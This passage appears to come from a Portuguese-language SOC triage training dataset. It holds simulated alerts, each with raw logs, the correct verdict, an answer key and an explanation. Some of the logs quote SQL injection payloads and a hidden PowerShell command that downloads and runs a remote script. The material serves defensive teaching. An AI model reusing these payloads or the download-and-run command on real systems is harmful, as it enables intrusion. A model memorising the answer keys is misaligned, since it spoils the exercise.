    "Distância": "9.870 km — exigiria pelo menos 11 horas de voo, não 22 minutos",
    "Detecção automática": "Azure AD Identity Protection já classificou como 'impossible travel'",
    "MFA": "Não há registro de MFA configurado para essa conta"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar para N2 / Forçar logout de todas as sessões / Reset de senha",
  explanation: "**Impossible travel** é um dos indicadores mais confiáveis e diretos de **conta comprometida** (T1078.004):\n\n• **Matemática simples prova o caso**: 9.870 km em 22 minutos é fisicamente impossível para uma pessoa real — isso só acontece quando duas sessões diferentes (vítima real + atacante usando credenciais roubadas) estão ativas simultaneamente em locais diferentes.\n• **Dispositivo desconhecido** no segundo login reforça que não é o mesmo usuário/equipamento.\n• **Ausência de MFA** nessa conta é o que permitiu o ataque ter sucesso só com a senha (provavelmente vazada ou phishada em outro lugar).\n• O próprio provedor de identidade (Azure AD) já fez essa detecção automaticamente, mas N1 precisa validar e agir — nunca feche um alerta de impossible travel sem confirmar com o usuário real primeiro.\n\nAção: **Contate o usuário real por canal alternativo (telefone, não email) pra confirmar se ele estava em São Paulo** (validação humana é importante aqui). Se confirmado que não foi ele em Amsterdã: force logout de todas as sessões ativas, force reset de senha, e **habilite MFA imediatamente** — essa conta não deveria estar sem segundo fator. Escale para N2 para revisar o que mais essa conta acessou durante a sessão maliciosa.",
  mitre: ["T1078.004 - Valid Accounts: Cloud Accounts"],
  dica: "Impossible travel quase nunca é falso positivo verdadeiro — mas VPNs corporativas mal configuradas às vezes mascaram a localização real, gerando alertas falsos. Por isso, sempre vale confirmar com o usuário antes de tomar a ação mais drástica, mesmo que o indicador técnico seja forte."
},

// ---------------------------------------------------------------
// 12. SUSPICIOUS LOGIN - False Positive (VPN corporativa)
// ---------------------------------------------------------------
{
  id: "ALT-10451",
  title: "Login from Unusual Country",
  severity: "low",
  category: "Account Compromise / Identity",
  source: "Identity Provider",
  timestamp: "2026-06-23 16:00:00",
  host: "N/A (cloud login)",
  user: "a.lima",
  status: "new",
  shortDesc: "Login bem-sucedido com geolocalização nos EUA para usuário baseado no Brasil.",
  rawLog: `[AzureAD] 2026-06-23T16:00:00Z SignInLog user=a.lima result=success location="Ashburn, VA, US" ip=52.94.236.18 app="Office365" device="Known device (corporate laptop)" mfa=passed
[AzureAD] ip_reputation=52.94.236.18 owner="Amazon AWS / Corporate VPN exit node (registered)"
[ITAM] known_corporate_vpn_ranges includes 52.94.236.0/24 (VPN corporativa - Cisco AnyConnect, configurada para sair via datacenter US-East)`,
  context: {
    "Localização do IP": "Ashburn, VA — datacenter AWS, é o nó de saída conhecido da VPN corporativa",
    "Dispositivo": "Dispositivo corporativo conhecido",
    "MFA": "Passou autenticação multifator com sucesso",
    "Faixa de IP": "Está documentada como range oficial da VPN corporativa da empresa",
    "Usuário": "a.lima — sem histórico de incidentes, login dentro do padrão de uso de VPN pra acessar recursos específicos"
  },
  correctVerdict: "false_positive",
  correctAction: "Fechar como falso positivo / Ajustar geo-allowlist",
  explanation: "Esse é um **falso positivo causado por infraestrutura de VPN corporativa**, um dos tipos mais comuns de ruído em ambientes que usam VPN com saída centralizada:\n\n• **O IP é uma faixa documentada e conhecida da VPN corporativa** — a empresa usa um nó de saída nos EUA (comum em VPNs corporativas que centralizam tráfego por datacenter), então o \"login dos EUA\" na verdade é o tráfego do usuário brasileiro passando por esse túnel.\n• **Dispositivo corporativo conhecido + MFA validado** reforçam que é o usuário legítimo.\n• **Sem histórico de incidentes** e padrão de uso normal.\n\nEsse tipo de alerta é extremamente comum em empresas com VPN corporativa mal mapeada nas regras de detecção de geolocalização. Ação: fechar como FP, e mais importante — **trabalhar com o time de engenharia de detecção para adicionar a faixa de IP da VPN corporativa à allowlist de geolocalização**, evitando que esse mesmo alerta dispare repetidamente para todo usuário que usa a VPN.\n\n**Atenção**: isso é diferente do caso de 'impossible travel' anterior — lá havia dois logins em locais diferentes em tempo impossível. Aqui é só uma localização inesperada, mas única, vinda de infraestrutura conhecida.",
  mitre: [],
  dica: "Geolocalização de IP é um sinal fraco isoladamente — sempre cruze com: a faixa de IP é VPN corporativa conhecida? O dispositivo é corporativo? Passou MFA? Esses fatores juntos geralmente resolvem o alerta sem precisar contatar o usuário."
},

// ---------------------------------------------------------------
// 13. DDOS / NETWORK - True Positive
// ---------------------------------------------------------------
{
  id: "ALT-10470",
  title: "Volumetric Traffic Spike Against Web Application",
  severity: "high",
  category: "Network / Availability",
  source: "WAF / Firewall / Network Monitoring",
  timestamp: "2026-06-23 19:45:00",
  host: "SRV-WEB-01",
  user: "N/A",
  status: "new",
  shortDesc: "Pico súbito de tráfego de mais de 50.000 requisições por minuto vindo de mais de 800 IPs diferentes, derrubando a aplicação web.",
  rawLog: `[WAF] 2026-06-23T19:45:00Z target=portal.empresa.com.br requests_per_min=52340 (baseline=~800/min) unique_source_ips=847 user_agent_pattern="uniform (96% identical UA string)"
[NetworkMonitor] 2026-06-23T19:46:30Z host=SRV-WEB-01 cpu=99% mem=94% status=degraded response_time_ms=avg_28000 (baseline=avg_120)
[WAF] 2026-06-23T19:47:00Z mitigation_status="rate_limiting triggered" blocked_requests=38000`,
  context: {
    "Volume de requisições": "52.340/min vs baseline normal de ~800/min — aumento de 65x",
    "Origem": "847 IPs únicos diferentes, distribuídos geograficamente, sem padrão de país específico",
    "User-Agent": "96% idêntico entre as requisições — sinal forte de tráfego automatizado/botnet, não usuários reais variados",
    "Impacto": "Servidor em 99% CPU, tempo de resposta 233x mais lento que o normal — aplicação praticamente indisponível",
    "Mitigação automática": "WAF já ativou rate limiting, bloqueando 38.000 requisições"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar para N2/NetSec / Ativar mitigação DDoS completa / Comunicar stakeholders",
  explanation: "Esse é um **ataque de DDoS (Distributed Denial of Service) volumétrico confirmado** (T1498):\n\n• **Volume 65x acima do baseline** combinado com **847 IPs únicos** é a assinatura clássica de um ataque distribuído — tráfego real de usuários não cresce dessa forma instantânea e distribuída.\n• **User-Agent quase idêntico em 96% das requisições** é extremamente revelador: usuários reais têm uma diversidade natural de browsers/dispositivos. UA uniforme em escala = tráfego gerado por script/botnet, não humanos.\n• **Impacto real e mensurável**: CPU em 99%, tempo de resposta 233x mais lento — isso já é uma interrupção de serviço em andamento, não uma ameaça teórica.\n• O WAF já está mitigando automaticamente, mas o volume ainda é alto o suficiente para degradar o serviço.\n\nAção: confirmar que a mitigação automática do WAF está funcionando, escalar para o time de **NetSec/Infra para ativar proteção DDoS completa** (rate limiting mais agressivo, possível ativação de serviço de proteção como Cloudflare/AWS Shield se disponível), e **comunicar proativamente stakeholders de negócio** sobre a degradação de serviço — disponibilidade é frequentemente responsabilidade compartilhada entre segurança e infraestrutura.",
  mitre: ["T1498 - Network Denial of Service"],
  dica: "Para diferenciar DDoS real de picos de tráfego legítimos (ex: lançamento de produto, campanha de marketing viral), olhe a uniformidade do User-Agent e a distribuição de IPs. Tráfego orgânico tem MUITA variedade de dispositivos/browsers; tráfego de ataque geralmente é uniforme demais."
},

// ---------------------------------------------------------------
// 14. INSIDER THREAT / POLICY VIOLATION - False Positive
// ---------------------------------------------------------------
{
  id: "ALT-10488",
  title: "USB Mass Storage Device Connected",
  severity: "low",
  category: "Policy Violation / Removable Media",
  source: "EDR / DLP",
  timestamp: "2026-06-24 10:30:00",
  host: "WKS-DESIGN-0008",
  user: "f.oliveira",
  status: "new",
  shortDesc: "Dispositivo USB de armazenamento foi conectado na estação de um designer.",
  rawLog: `[EDR] 2026-06-24T10:30:00Z host=WKS-DESIGN-0008 user=f.oliveira event=usb_device_connected device="SanDisk Ultra 64GB" serial=4C530001234 vendor_id=0781 approved=true (registrado em ITAM como dispositivo corporativo)
[DLP] 2026-06-24T10:31:15Z host=WKS-DESIGN-0008 event=file_copy direction=to_usb files=["Logo_Cliente_v3.ai", "Apresentacao_Final.pptx"] classification=internal (não confidencial)
[ITAM] device_owner=f.oliveira department="Design" purpose="Transporte de arquivos para apresentação em cliente externo (aprovado por gestor em 2026-06-20)"`,
  context: {
    "Dispositivo": "Pendrive corporativo registrado e aprovado no inventário de TI",
    "Usuário": "f.oliveira — Designer, função envolve regularmente transporte de arquivos para apresentações externas",
    "Arquivos copiados": "Arquivo de logo e apresentação — classificados como 'internal', não 'confidencial' ou 'restrito'",
    "Aprovação": "Uso já pré-aprovado pelo gestor para essa finalidade específica, registrado 4 dias antes",
    "Política da empresa": "USB permitido para dispositivos registrados no ITAM, bloqueado por padrão para não-registrados"
  },
  correctVerdict: "false_positive",
  correctAction: "Fechar como falso positivo",
  explanation: "Esse é um **falso positivo de baixo risco**, e ilustra um tipo comum de alerta que existe mais para **visibilidade/auditoria** do que para indicar ameaça real:\n\n• **Dispositivo registrado e aprovado** no inventário de TI — não é um USB desconhecido ou não autorizado.\n• **Arquivos copiados são de classificação 'internal'**, não confidencial/restrito — não há dados sensíveis envolvidos.\n• **Contexto de negócio claro e documentado**: designer levando material de apresentação para cliente, com aprovação prévia do gestor.\n• A política da empresa já prevê esse uso (USB registrado é permitido), então o alerta está disparando como esperado para fins de **auditoria/rastreabilidade**, não porque algo está errado.\n\nAção: fechar como FP. Esse tipo de alerta de baixa severidade geralmente não precisa de investigação aprofundada — ele existe para criar um rastro de auditoria (\"quem copiou o quê, quando, para onde\"), não necessariamente para gerar investigação a cada ocorrência. Se o volume desse tipo de alerta for alto, pode ser candidato a **apenas logar sem gerar alerta ativo**, reservando alertas de USB para casos de dispositivos não registrados ou arquivos confidenciais.",
  mitre: [],
  dica: "Nem todo alerta existe para indicar ataque — alguns existem para auditoria e rastreabilidade. Aprenda a diferenciar 'isso é uma ameaça' de 'isso é um registro de atividade normal que a política exige monitorar'. Isso evita gastar tempo de investigação onde não é necessário."
},

// ---------------------------------------------------------------
// 15. SQL INJECTION ATTEMPT - True Positive
// ---------------------------------------------------------------
{
  id: "ALT-10502",
  title: "SQL Injection Attempt Detected on Login Form",
  severity: "high",
  category: "Web Application Attack",
  source: "WAF",
  timestamp: "2026-06-24 13:12:00",
  host: "SRV-WEB-02",
  user: "N/A",
  status: "new",
  shortDesc: "WAF bloqueou múltiplas tentativas de SQL injection no formulário de login do portal do cliente.",
  rawLog: `[WAF] 2026-06-24T13:12:00Z target=portal.empresa.com.br/login src_ip=103.45.78.221 payload="admin' OR '1'='1'--" field=username action=blocked rule="SQLi_Generic_Tautology"
[WAF] 2026-06-24T13:12:03Z src_ip=103.45.78.221 payload="' UNION SELECT username,password FROM users--" field=username action=blocked rule="SQLi_UnionSelect"
[WAF] 2026-06-24T13:12:08Z src_ip=103.45.78.221 payload="1'; DROP TABLE users;--" field=username action=blocked rule="SQLi_DestructiveCommand"
[WAF] 2026-06-24T13:12:15Z src_ip=103.45.78.221 total_attempts=23 in_window="20 segundos" all_status=blocked`,
  context: {
    "IP de origem": "103.45.78.221 — sem histórico prévio de acesso legítimo ao portal",
    "Padrões de ataque": "Tautologia (OR 1=1), UNION-based injection, e comando destrutivo (DROP TABLE) — progressão clássica de teste manual/automatizado de SQLi",
    "Resultado": "TODAS as 23 tentativas foram bloqueadas pelo WAF",
    "Velocidade": "23 tentativas em 20 segundos — consistente com ferramenta automatizada (ex: sqlmap) ou script",
    "Campo afetado": "Campo de username no formulário de login — superfície de ataque comum"
  },
  correctVerdict: "true_positive",
  correctAction: "Confirmar bloqueio efetivo / Adicionar IP à blocklist / Monitorar",
  explanation: "Esse é um **ataque de SQL Injection real e confirmado** (T1190), mas com um detalhe importante: **foi 100% bloqueado pelo WAF**.\n\n• **Os payloads são inequivocamente maliciosos**: tautologia clássica ('OR 1=1'), tentativa de extração de credenciais via UNION SELECT, e até um comando destrutivo (DROP TABLE) — não há ambiguidade aqui, é teste de exploração real.\n• **Velocidade e progressão dos payloads** sugerem uso de ferramenta automatizada de pentest/ataque (como sqlmap), testando diferentes técnicas de injection em sequência.\n• **O ponto crítico**: apesar de ser 100% malicioso, **todas as tentativas foram bloqueadas com sucesso** — isso muda a *prioridade* da resposta, mas não o veredito. Ainda é True Positive porque houve intenção e tentativa de ataque real, mesmo que não tenha tido sucesso.\n\nAção: classificar como True Positive, mas como o WAF conteve o ataque, a ação é menos urgente que um ataque bem-sucedido — **adicionar o IP de origem à blocklist** para prevenir tentativas futuras, confirmar que não há outros vetores sendo testados pelo mesmo IP, e documentar o evento. Vale também revisar se a aplicação tem proteções de borda (prepared statements, ORM) como defesa em profundidade, não dependendo só do WAF.",
  mitre: ["T1190 - Exploit Public-Facing Application"],
  dica: "Ataque bloqueado com sucesso ainda é True Positive — a intenção maliciosa e a tentativa real de exploração aconteceram. O que muda é a urgência da resposta (não houve impacto), não a classificação do veredito. Não confunda 'foi bloqueado' com 'não foi um ataque real'."
},

// ---------------------------------------------------------------
// 16. SUSPICIOUS SCHEDULED TASK - True Positive (persistence)
// ---------------------------------------------------------------
{
  id: "ALT-10515",
  title: "New Scheduled Task Created with Suspicious Command",
  severity: "high",
  category: "Persistence",
  source: "EDR / Windows Event Log",
  timestamp: "2026-06-24 18:20:00",
  host: "WKS-RH-0014",
  user: "SYSTEM",
  status: "new",
  shortDesc: "Nova tarefa agendada criada para executar a cada 5 minutos, rodando script PowerShell que baixa conteúdo de IP externo.",
  rawLog: `[WinSec] 2026-06-24T18:20:00Z EventID=4698 (scheduled task created) TaskName="\\Microsoft\\Windows\\WindowsUpdate\\SystemCheck" Author=NT AUTHORITY\\SYSTEM Trigger="Repeat every 5 minutes, indefinitely"
[TaskScheduler] Action="powershell.exe -WindowStyle Hidden -Command IEX(New-Object Net.WebClient).DownloadString('http://194.61.55.13/payload.ps1')"
[EDR] 2026-06-24T18:25:00Z host=WKS-RH-0014 process=powershell.exe network_connection dest_ip=194.61.55.13 dest_port=80 status=connection_attempt_failed (bloqueado por proxy)`,
  context: {
    "Nome da tarefa": "Disfarçada como tarefa do Windows Update ('SystemCheck'), mas em caminho não padrão",
    "Comando": "PowerShell oculto baixando e executando script de IP externo via IEX (Invoke-Expression) — técnica clássica de fileless malware",
    "Frequência": "A cada 5 minutos, indefinidamente — mecanismo de persistência e possível retry de C2",
    "IP de destino": "194.61.55.13 — sem reputação conhecida, fora de qualquer faixa de IP da Microsoft",
    "Status da conexão": "Bloqueada pelo proxy corporativo — mitigação parcial já em efeito"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar para N2 / Remover tarefa agendada / Investigar causa raiz",
  explanation: "Esse é um caso claro de **mecanismo de persistência malicioso** (T1053.005):\n\n• **Nome disfarçado** ('SystemCheck' sob o caminho do Windows Update) é uma tentativa deliberada de se camuflar como atividade legítima do sistema — técnica de masquerading (T1036.004).\n• **Download e execução via IEX (Invoke-Expression) de URL externa** é a técnica clássica de 'fileless' malware: o payload nunca toca o disco como arquivo, é executado direto na memória via PowerShell, dificultando detecção por antivírus tradicional baseado em arquivo.\n• **Execução a cada 5 minutos indefinidamente** garante que, mesmo que a primeira tentativa falhe ou o processo seja matado, ele vai tentar de novo — esse é o propósito de um mecanismo de persistência.\n• **A conexão foi bloqueada pelo proxy** — uma boa notícia parcial, mas a tarefa maliciosa **ainda existe no sistema** e vai continuar tentando indefinidamente até ser removida.\n\nAção: apesar do bloqueio de rede ter evitado o pior, a tarefa agendada em si **precisa ser removida** e a causa raiz investigada (como ela foi criada? Houve outro comprometimento que a SYSTEM executou isso?). Escalar para N2 para análise forense de como esse mecanismo foi instalado — geralmente scheduled tasks maliciosas como SYSTEM indicam que o atacante já tinha privilégios elevados no host.",
  mitre: ["T1053.005 - Scheduled Task/Job: Scheduled Task", "T1036.004 - Masquerading: Masquerade Task or Service", "T1059.001 - PowerShell"],
  dica: "Tarefas agendadas criadas como SYSTEM com nomes que imitam componentes do Windows são um padrão de persistência muito comum. Sempre olhe o Author/contexto de execução e o caminho real da tarefa — nomes bonitos não significam nada, o comportamento é o que importa."
},

// ---------------------------------------------------------------
// 17. VULNERABILITY SCAN - False Positive (pentest autorizado)
// ---------------------------------------------------------------
{
  id: "ALT-10530",
  title: "Network Reconnaissance / Port Scan Detected",
  severity: "medium",
  category: "Reconnaissance",
  source: "IDS/IPS",
  timestamp: "2026-06-25 09:00:00",
  host: "Múltiplos hosts (range 10.0.0.0/16)",
  user: "N/A",
  status: "new",
  shortDesc: "Varredura de portas sistemática detectada contra toda a rede interna, originada de um único host.",
  rawLog: `[IDS] 2026-06-25T09:00:00Z src_ip=10.0.5.200 event=port_scan_detected scope="10.0.0.0/16" ports_scanned="1-65535" hosts_scanned=1847 scan_type="SYN scan (nmap signature)"
[ChangeManagement] ticket=CHG-22841 title="Pentest Autorizado Q2 2026 - Avaliação de Segurança Interna" status=approved window="2026-06-24 a 2026-06-26" approved_by="CISO"
[ITAM] host_10.0.5.200 = "Estação autorizada para equipe de pentest externo (NDA assinado)"`,
  context: {
    "Origem": "10.0.5.200 — host especificamente provisionado para a equipe de pentest contratada",
    "Escopo": "Toda a rede interna (10.0.0.0/16), 1847 hosts escaneados — escala consistente com avaliação completa de segurança",
    "Assinatura": "Padrão de SYN scan do Nmap, ferramenta padrão de pentest",
    "Change Management": "Ticket CHG-22841 aprovado pelo CISO, com janela de execução que cobre exatamente esse período",
    "Documentação": "Host identificado no ITAM como estação autorizada da equipe de pentest externo"
  },
  correctVerdict: "false_positive",
  correctAction: "Fechar como falso positivo / Confirmar com change ticket",
  explanation: "Esse é um **falso positivo por atividade autorizada** — um dos tipos mais importantes de validar corretamente, porque envolve **pentest contratado e aprovado pela liderança**:\n\n• **Existe um ticket de change management aprovado pelo CISO** cobrindo exatamente esse período e essa atividade — esse é o dado mais importante do caso.\n• **O host de origem está documentado e autorizado** especificamente para essa finalidade.\n• A escala (toda a rede /16) e a assinatura de ferramenta (Nmap) são **exatamente o que se espera** de uma avaliação de segurança legítima e abrangente.\n\n**Mas atenção a um detalhe pedagógico importante**: isso só é seguro classificar como FP porque você **confirmou a existência do ticket de change management antes de fechar**. Nunca feche um alerta de port scan como FP só porque parece com pentest — sempre confirme a documentação. Se você visse esse exato alerta SEM o ticket de change aprovado, o veredito teria que ser True Positive (reconhecimento ativo de rede, possível preparação para ataque) até prova em contrário.\n\nAção: fechar como FP, citando o ticket CHG-22841 como evidência, e documentar no caso para referência futura durante a janela do pentest (24-26/06), já que provavelmente vão aparecer mais alertas similares desse mesmo host nesse período.",
  mitre: ["T1595.001 - Active Scanning: Scanning IP Blocks (técnica usada, mas autorizada neste contexto)"],
  dica: "Pentest autorizado é uma das categorias de FP mais perigosas de classificar errado — porque o comportamento técnico é IDÊNTICO a um ataque real. A ÚNICA coisa que diferencia é a documentação/aprovação formal. Sempre confirme o ticket antes de fechar, nunca assuma que 'parece pentest' é suficiente."
},

// ---------------------------------------------------------------
// 18. C2 BEACONING - True Positive (sophisticated/subtle)
// ---------------------------------------------------------------
{
  id: "ALT-10555",
  title: "Periodic Low-Volume Outbound Connections - Possible C2 Beaconing",
  severity: "medium",
  category: "Command & Control",
  source: "Network Traffic Analysis / SIEM Correlation",
  timestamp: "2026-06-25 14:00:00",
  host: "SRV-WEB-03",
  user: "svc_webapp",
  status: "new",
  shortDesc: "Conexões periódicas de baixo volume para domínio externo recém-registrado, em intervalos quase exatos de 60 segundos.",
  rawLog: `[NetFlow] 2026-06-25T14:00:00Z src=SRV-WEB-03 dst=cdn-analytics-edge.net dest_ip=45.142.214.88 bytes=842 interval_pattern="59-61 segundos (alta regularidade)" duration_observed="6 horas, 360 conexões"
[DNS] 2026-06-25T08:00:00Z query="cdn-analytics-edge.net" domain_age="11 dias" registrar="privacy-protected" first_seen_in_network=true
[TLS] cert_subject="CN=cdn-analytics-edge.net" cert_issued="12 dias atrás" cert_issuer="Let's Encrypt (auto-issued, comum em infra descartável)"
[Process] host=SRV-WEB-03 binary_making_connection="/opt/webapp/modules/cache_helper.so" (não presente no manifesto original de deploy da aplicação)`,
  context: {
    "Padrão de conexão": "360 conexões em 6 horas, quase exatamente a cada 60 segundos — regularidade matemática que tráfego humano/aplicacional normal não tem",
    "Domínio": "cdn-analytics-edge.net — registrado há apenas 11 dias, nome desenhado para parecer serviço de CDN/analytics legítimo",
    "Volume por conexão": "842 bytes — pequeno e consistente, típico de heartbeat/check-in de C2, não de transferência de dados real",
    "Certificado TLS": "Emitido há 12 dias via Let's Encrypt — não é suspeito por si só (Let's Encrypt é amplamente legítimo), mas a idade combinada com o domínio novo é o sinal",
    "Binário de origem": "Arquivo .so que não estava no manifesto original de deploy da aplicação — possível módulo malicioso injetado"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar para N2 / IR / Análise forense do binário",
  explanation: "Esse é o tipo de caso **mais sutil e mais importante de aprender a reconhecer** — C2 beaconing não tem a urgência visual de um ransomware, mas é igualmente perigoso porque indica **acesso persistente e silencioso já estabelecido**:\n\n• **Regularidade quase perfeita** (59-61 segundos, 360 vezes) é o indicador mais forte aqui. Tráfego humano e até a maioria do tráfego de aplicação legítima tem variação natural; batimento cardíaco de C2 malware é desenhado para ser regular e discreto (T1071 - Application Layer Protocol, T1573 - Encrypted Channel).\n• **Volume pequeno e consistente** (842 bytes) é típico de um 'check-in' — o malware perguntando ao servidor C2 'tem comando pra mim?' repetidamente, não uma exfiltração ativa (que teria volume variável e maior).\n• **Domínio jovem (11 dias) com nome de disfarce** ('cdn-analytics-edge' soa como infraestrutura legítima de CDN) é uma técnica comum para evitar bloqueio por reputação/categoria.\n• **O detalhe mais técnico e crucial**: existe um **binário (.so) rodando no servidor que não estava no manifesto de deploy original** — isso sugere que algo foi injetado/modificado na aplicação, possivelmente via vulnerabilidade na própria aplicação web ou supply chain comprometido.\n\nAção: esse caso exige **análise forense do binário suspeito** (qual é sua função real, quando foi colocado, por quem), bloqueio do domínio C2, e investigação de como esse arquivo chegou no servidor — provavelmente via exploração de vulnerabilidade na aplicação web. Esse tipo de achado costuma abrir um incidente maior, já que normalmente não é o único artefato deixado pelo atacante.",
  mitre: ["T1071 - Application Layer Protocol", "T1573 - Encrypted Channel", "T1554 - Compromise Host Software Binary"],
  dica: "C2 beaconing raramente parece 'óbvio' como um ataque. O sinal está na REGULARIDADE matemática do tráfego e no volume pequeno e constante — não no volume ou na 'cara' maliciosa do destino. Ferramentas de Network Traffic Analysis (NTA) e baseline de tráfego são essenciais pra pegar esse tipo de ameaça que passa despercebida em análise manual de log único."
}

];
